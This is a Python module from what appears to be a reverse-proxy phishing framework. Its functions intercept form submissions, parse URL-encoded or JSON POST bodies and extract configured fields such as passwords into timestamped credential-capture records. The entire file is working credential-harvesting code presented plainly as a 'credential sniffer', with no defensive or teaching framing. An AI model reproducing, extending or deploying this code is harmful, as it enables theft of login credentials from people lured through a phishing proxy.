"""
Credential sniffer for the reverse proxy hooklet.
Intercepts form submissions and extracts credentials based on hooklet config.
"""

from __future__ import annotations

import logging
from datetime import datetime, timezone
from urllib.parse import parse_qs

logger = logging.getLogger("dominate.hooklet.cred_sniffer")


def extract_credentials(
    body: bytes,
    content_type: str,
    selectors: list[dict],
    url: str,
) -> dict | None:
    """Extract credentials from a POST request body.

    selectors: list of {"selector": "input[name='passwd']", "label": "password"}
    We match on the 'name' attribute extracted from the CSS selector pattern.
    """
    if not body or not selectors:
        return None

    fields = _parse_form_body(body, content_type)
    if not fields:
        return None

    wanted = {}
    for sel in selectors:
        name = _extract_field_name(sel.get("selector", ""))
        label = sel.get("label", name)
        if name:
            wanted[name] = label

    captured = {}
    for field_name, values in fields.items():
        if field_name in wanted:
            captured[wanted[field_name]] = values[0] if len(values) == 1 else values

    if not captured:
        return None

    return {
        "type": "credential",
        "source": "proxy_capture",
        "url": url,
        "data": captured,
        "timestamp": datetime.now(timezone.utc).isoformat(),
    }


def _parse_form_body(body: bytes, content_type: str) -> dict[str, list[str]] | None:
    """Parse URL-encoded or JSON form body."""
    ct = content_type.lower()

    if "application/x-www-form-urlencoded" in ct:
        try:
            return parse_qs(body.decode("utf-8", errors="replace"))
        except Exception:
            return None

    if "application/json" in ct:
        import json
        try:
            data = json.loads(body)
            if isinstance(data, dict):
                return {k: [str(v)] for k, v in data.items()}
        except Exception:
            return None

    return None


def _extract_field_name(css_selector: str) -> str | None:
    """Extract the field name from a CSS selector like input[name='passwd']."""
    import re
    match = re.search(r"""\[name=['"]?([^'"\]]+)['"]?\]""", css_selector)
    return match.group(1) if match else None
